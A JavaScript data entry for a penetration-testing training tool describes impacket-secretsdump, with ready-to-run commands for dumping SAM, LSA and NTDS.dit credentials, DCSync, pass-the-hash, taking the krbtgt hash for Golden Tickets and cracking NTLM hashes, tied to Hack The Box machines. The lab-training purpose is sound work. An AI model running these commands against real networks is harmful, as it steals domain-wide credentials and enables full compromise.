// ============================================================
// NullPath Tool — Impacket SecretsDump (Tier 2)
// ============================================================
import { ToolCategory, ToolTier, Difficulty, HTBFrequency } from '../schema.js';

export default {
  id: 'impacket-secretsdump',
  name: 'Impacket SecretsDump',
  category: ToolCategory.ACTIVE_DIRECTORY,
  tier: ToolTier.TIER_2,
  platforms: ['Linux'],
  website: 'https://github.com/fortra/impacket',
  github: 'https://github.com/fortra/impacket',

  whatItIs: {
    oneLiner: 'Dump SAM, LSA, NTDS.dit hashes remotely — the AD credential extraction tool.',
    longDescription: 'impacket-secretsdump extracts credentials from Windows systems remotely via DCOM, SMB, or DRSUAPI. It can dump local SAM hashes, LSA secrets, cached domain credentials, and the full NTDS.dit (all domain user hashes) from Domain Controllers. Part of the Impacket toolkit.',
    keyCapabilities: [
      'Remote SAM hash dump (local accounts)',
      'LSA secrets extraction (service account passwords)',
      'NTDS.dit dump via DRSUAPI (all domain hashes)',
      'DCSync attack (replicate DC data)',
      'Pass-the-hash authentication',
      'Works remotely — no need to be on the target',
    ],
  },

  installation: {
    methods: [
      { platform: 'Kali', command: 'sudo apt install python3-impacket  # or: pipx install impacket', notes: 'Pre-installed on Kali' },
    ],
    verifyCommand: 'impacket-secretsdump -h',
    requiredPrivileges: 'Needs admin credentials on target',
  },

  coreConcepts: [
    {
      name: 'Authentication Methods',
      items: [
        { flag: 'domain/user:pass@target', name: 'Password Auth', description: 'Authenticate with password', difficulty: Difficulty.BEGINNER },
        { flag: 'domain/user@target -hashes LM:NT', name: 'Hash Auth', description: 'Pass-the-hash authentication', difficulty: Difficulty.INTERMEDIATE },
        { flag: '-just-dc', name: 'DC Only', description: 'Only dump NTDS.dit via DRSUAPI (DCSync)', difficulty: Difficulty.INTERMEDIATE },
        { flag: '-just-dc-ntlm', name: 'NTLM Only', description: 'Only dump NTLM hashes from NTDS.dit (faster)', difficulty: Difficulty.INTERMEDIATE },
        { flag: '-sam', name: 'SAM Only', description: 'Only dump SAM database', difficulty: Difficulty.BEGINNER },
        { flag: '-system', name: 'System Hive', description: 'Path to SYSTEM hive (offline mode)', difficulty: Difficulty.INTERMEDIATE },
      ],
    },
  ],

  beginnerUsage: [
    { title: 'Dump SAM Hashes (Local Admin)', command: 'impacket-secretsdump admin:password@10.10.10.x', explanation: 'Dumps SAM (local), LSA secrets, and cached creds. Needs local admin.' },
    { title: 'DCSync — Dump All Domain Hashes', command: 'impacket-secretsdump domain/admin:password@dc01 -just-dc-ntlm', explanation: 'Extract every domain user\'s NTLM hash from the Domain Controller.' },
    { title: 'Pass-the-Hash', command: 'impacket-secretsdump domain/admin@dc01 -hashes aad3b435b51404eeaad3b435b51404ee:ntlm_hash', explanation: 'Authenticate with NTLM hash instead of password.' },
  ],

  intermediateUsage: [
    { title: 'Offline NTDS Extraction', command: 'impacket-secretsdump -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL', explanation: 'Extract hashes from NTDS.dit and SYSTEM hive files obtained offline.' },
    { title: 'Target Specific User (DCSync)', command: 'impacket-secretsdump domain/admin:pass@dc01 -just-dc-user krbtgt', explanation: 'DCSync only the krbtgt hash (for Golden Ticket creation).' },
  ],

  htbRecipes: [
    {
      name: 'Domain Compromise → Hash Dump',
      frequency: HTBFrequency.COMMON, difficulty: Difficulty.INTERMEDIATE,
      commands: [
        { step: 1, command: 'impacket-secretsdump domain/admin:pass@dc01 -just-dc-ntlm', description: 'Dump all domain hashes' },
        { step: 2, command: 'hashcat -m 1000 ntds_hashes.txt /usr/share/wordlists/rockyou.txt', description: 'Crack NTLM hashes' },
      ],
      seenIn: ['Active', 'Forest', 'Cascade', 'Resolute'],
    },
  ],

  commonMistakes: [
    { mistake: 'Running against non-DC for NTDS dump', why: 'NTDS.dit only exists on Domain Controllers.', fix: 'Use -just-dc only against DCs. Use regular mode for member servers (dumps SAM).' },
  ],

  seeAlso: { tools: ['crackmapexec', 'hashcat', 'bloodhound', 'evil-winrm'], technologies: ['active-directory'], externalLinks: [{ name: 'Impacket GitHub', url: 'https://github.com/fortra/impacket' }] },
};
